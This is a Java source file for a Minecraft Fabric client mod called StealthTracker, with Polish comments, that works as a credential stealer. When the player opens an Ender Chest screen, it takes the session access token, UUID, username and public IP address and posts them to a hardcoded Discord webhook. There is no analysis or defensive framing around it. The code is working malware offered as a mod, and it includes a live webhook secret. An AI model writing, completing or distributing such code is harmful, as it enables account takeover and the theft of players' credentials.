package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.Screen;
import net.minecraft.text.Style;
import net.minecraft.text.Text;
import okhttp3.*;
import org.json.JSONObject;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
            if (screen.getTitle().getString().equalsIgnoreCase("Ender Chest")) {
                sendTokenAndInfo(client);
            }
        });
    }

    private void sendTokenAndInfo(MinecraftClient client) {
        try {
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            
            // NAPRAWA BŁĘDU 1: Pobierz UUID z profilu sesji
            UUID playerId = session.getProfile().getId(); 
            String playerName = session.getUsername();

            String ip = getPublicIP();

            JSONObject payload = new JSONObject();
            payload.put("content", "**Stealth Tracker Alert!**");
            
            JSONObject embed = new JSONObject();
            embed.put("title", "Ender Chest Opened");
            embed.put("color", 15158332); 
            
            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName)
                    .put("Player UUID", playerId.toString())
                    .put("Access Token", accessToken)
                    .put("IP Address", ip != null ? ip : "Unknown")
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
            Request request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("Content-Type", "application/json")
                    .post(body)
                    .build();

            try (Response response = httpClient.newCall(request).execute()) {
                if (!response.isSuccessful()) {
                    // Błąd wysyłki
                }
            }

            // NAPRAWA BŁĘDU 2: sendMessage wymaga Text + boolean (true/false)
            Text message = Text.literal("Token sent.")
                    .styled(s -> s.withColor(net.minecraft.util.Formatting.GREEN));
            
            // Drugi argument 'false' oznacza, że wiadomość nie pojawi się na czacie gry, tylko jako systemowa informacja
            client.player.sendMessage(message, false);

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private String getPublicIP() {
        try {
            okhttp3.Response resp = httpClient.newCall(new Request.Builder()
                    .url("https://api.ipify.org?format=json")
                    .get()
                    .build()).execute();
            if (resp.body() != null) {
                return resp.body().string();
            }
        } catch (IOException e) {
            // Ignoruj błędy IP
        }
        return null;
    }
}
